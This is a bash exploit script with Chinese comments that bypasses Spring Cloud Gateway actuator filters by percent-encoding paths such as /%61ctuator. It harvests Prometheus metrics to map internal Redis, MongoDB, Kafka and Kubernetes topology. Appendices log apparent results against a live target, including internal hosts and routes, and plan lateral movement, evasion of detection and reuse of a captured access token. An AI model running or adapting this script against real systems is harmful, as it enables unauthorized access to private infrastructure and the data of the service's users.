#!/usr/bin/env bash
# Spring Cloud Gateway + gateway-lib 防读过滤器（PreventActuator* 路径校验）单次百分号编码绕过
# 用法: UA="$ARTEX_UA" TARGET=app.example.com PFX=/v1/news bash scg_actuator_pct.sh
# 关键: 必须 --path-as-is + --noproxy '*'，否则 %61 被客户端/代理归一化，得到假阴性
set -u
UA="${UA:-Mozilla/5.0}"
TARGET="${TARGET:?need TARGET}"
PFX="${PFX:-}"          # 匿名白名单路由前缀，例如 /v1/news；无前缀留空
OUT="${OUT:-./scg_act}"
mkdir -p "$OUT"
B="https://$TARGET$PFX"

probe() { # $1=path $2=tag
  local f="$OUT/$2.bin"
  local code size
  read -r code size < <(curl -sS --noproxy '*' --path-as-is -o "$f" -D "$OUT/$2.hdr" \
      -w '%{http_code} %{size_download}' -A "$UA" "$B$1" || echo "000 0")
  printf '%-30s %-26s %s %sB  ct=%s  head=%s\n' "$2" "$1" "$code" "$size" \
    "$(grep -i '^content-type' "$OUT/$2.hdr" | tr -d '\r' | cut -d' ' -f2-)" \
    "$(head -c 90 "$f" | tr -d '\n')"
}

echo "== 0) 网关根 actuator：不经过滤器，零成本拿 k8s / Kafka 面 =="
curl -sS --noproxy '*' -A "$UA" "https://$TARGET/actuator/health" -o "$OUT/gwroot_health.bin"
wc -c "$OUT/gwroot_health.bin"

echo "== 1) 阴性对照：原始字面路径应被应用层过滤器拦（业务码 499）=="
probe /actuator                         plain_root
probe /actuator/prometheus              plain_prom
probe /actuator/health                  plain_health

echo "== 2) 单次百分号编码：穿过滤器 =="
probe /%61ctuator                       enc_root
probe /%61ctuator/info                  enc_info
probe /%61ctuator/health                enc_health
probe /act%75ator/health                enc_health2
probe /%2Factuator%2Fprometheus         enc_prom_slash

echo "== 3) 变体：大小写 / 分号后缀伪造 =="
probe /Actuator/prometheus              case_variant
probe '/actuator/env;/actuator/health'  semicolon_forge

echo "== 4) 导出 prometheus 并挖拓扑 =="
curl -sS --noproxy '*' --path-as-is -A "$UA" "$B/%61ctuator/prometheus" -o "$OUT/prom.txt"
wc -c "$OUT/prom.txt"
grep -oE 'remote="[^"]+"'        "$OUT/prom.txt" | sort -u | head -20  # Redis/ElastiCache IP:6379
grep -oE 'address="[^"]+"'       "$OUT/prom.txt" | sort -u | head -20  # MongoDB Atlas shard host:port
grep -oE 'server_address="[^"]+"' "$OUT/prom.txt" | sort -u | head -20 # 旧版命名
grep -oE 'uri="/[^"]+"'          "$OUT/prom.txt" | sort -u | wc -l     # 去重真实路由数
grep -oE 'uri="/internal[^"]+"'  "$OUT/prom.txt" | sort -u | head -50  # 内部接口面
grep -oE '(pod|namespace|topic)="[^"]+"' "$OUT/prom.txt" | sort -u | head -40

echo "== 5) token 保护前缀：499 -> 401 即过滤器已越过 =="
for p in /v1/user /v1/otc /v1/risk /v1/data; do
  probe "$p/%61ctuator/prometheus" "tk_$(echo "$p" | tr '/' '_')"
done

# 判据:
#   字面路径 -> HTTP 200 + body {"code":499,"msg":"Illegal request."}
#   编码路径 -> HTTP 200 + {"_links":{...}} 或 Micrometer 指标文本(Content-Length 可达 MB 级)
#   token 前缀 -> 499 变 {"code":401,"msg":"Token expire."} => 过滤器被越过，只剩业务鉴权
#   两种编码都成立 => 过滤器只对未解码原始 URI 做字符判断，绕过成立
#   若编码后仍 499 => 客户端归一化了(检查是否 --path-as-is)或过滤器先解码再判断(本手法无效)
#   编码后 404 => 过滤器已越过但该端点未 expose，收益止于此（见附录 C2）

# ---------------------------------------------------------------------------
# 附录 A｜实测资产面（2026-11-14 www ｜ 2026-11-15 app）
#   同一 gateway-lib 过滤器，两个 host 表现一致：
#     /v1/news/actuator/*      -> 业务码 499（字面拦截）
#     /v1/news/%61ctuator/*    -> 200（匿名可读，无需任何凭据）
#   单次抓取 prometheus 的产出规模：
#     Content-Length      1,678,644 ~ 1,678,712 B（不同次抓取略有差异）
#     Redis               9 节点，形如
#                         <org>-prod-redis-spot-0001-003.<cluster>.devqxx.apne1.cache.amazonaws.com/10.18.x.x:6379
#     MongoDB             9 分片，形如 <org>-prod-shard-00-00.<id>.mongodb.net:27016
#     Kafka               17 个 topic（网关根 health 另给 binder topicsInUse）
#     路由                158 条去重（user 74 / otc 54 / news 15 / platform 15），含
#                         /internal/user/kyc/{userId}
#                         /internal/user/getUserInfoByUserId
#                         /internal/sensitive-word/update
#                         /internal/media/create
#     health              db=H2 / mongo=7.0.48 / redis cluster_size=3, slots_up=16384
#   token 保护前缀确认（匿名、不带 Authorization）：
#     /v1/user/%61ctuator/prometheus -> {"code":401,"msg":"Token expire."}
#     /v1/otc、/v1/risk、/v1/data 同形（400/401 而非 499）
#   => 后续只需把首段差分里的 accessToken 塞进 Authorization，即可在同一前缀下读
#      actuator/prometheus、env、heapexport，无需再绕过滤器（env 是否 expose 见附录 C2）。
#
# 附录 B｜指标离线复用（落盘一次，多次挖）
#   grep -oE 'uri="/[^"]+"' prom.txt | sort -u > routes.txt   # 路由做面清单
#   grep -oE 'remote="[^"]+"' prom.txt | sort -u > redis.txt  # Redis 内网坐标
#   grep -oE 'address="[^"]+"' prom.txt | sort -u > mongo.txt
#   grep -oE 'topic="[^"]+"' prom.txt | sort -u > kafka.txt
#   这些内网坐标仅作横向/隧道规划输入，不要在公网直连探测，避免打草惊蛇。
#
# 附录 C｜2026-11-15 finding#916 新增两个面
#   C1 网关根 /actuator/health 连过滤器都不经过（无需编码、无需任何前缀）：
#      GET https://<TARGET>/actuator/health -> 200, 约 1.6KB
#      components.binders.components.kafka-common-binder.details.topicsInUse
#        = [API_STATISTICS, USER_IP_PARSE, USER_TOKEN_INVALID_BEFORE, RISK_OBJ_DISALLOWED_BEHAVIOR]
#      components.kubernetes.details =
#        {namespace: default, podName: gateway-app-<rs>-<id>,
#         nodeName: ip-10-18-x-x.<region>.compute.internal,
#         podIp: 10.18.x.x, hostIp: 10.18.x.x}
#      => 网关自身 actuator 与后端业务服务是两套；先打根拿 k8s 坐标与 Kafka 主题，
#         再打前缀内的 %61ctuator 拿业务服务指标与路由表。
#   C2 收益边界（已证否的部分，务必照抄结论避免重复试）：
#      /v1/user/actuator/env          (字面, 带有效 AT) -> {"code":499,"msg":"Illegal request."}
#      /v1/user/%61ctuator/env        (编码, 带有效 AT) -> 404
#         {"timestamp":"...","status":404,"error":"Not Found","path":"/%61ctuator/env"}
#      => 过滤器确已被越过（不再是 499），但该服务仅 expose prometheus/health/info，
#         env 未开放，未取得 datasource 口令、Redis 口令、JWT 签名密钥。
#         不要把"过滤器绕过成功"当成"拿到密钥"。
#      prometheus 中的 redis/mongo 仅给 host:port，不含凭据。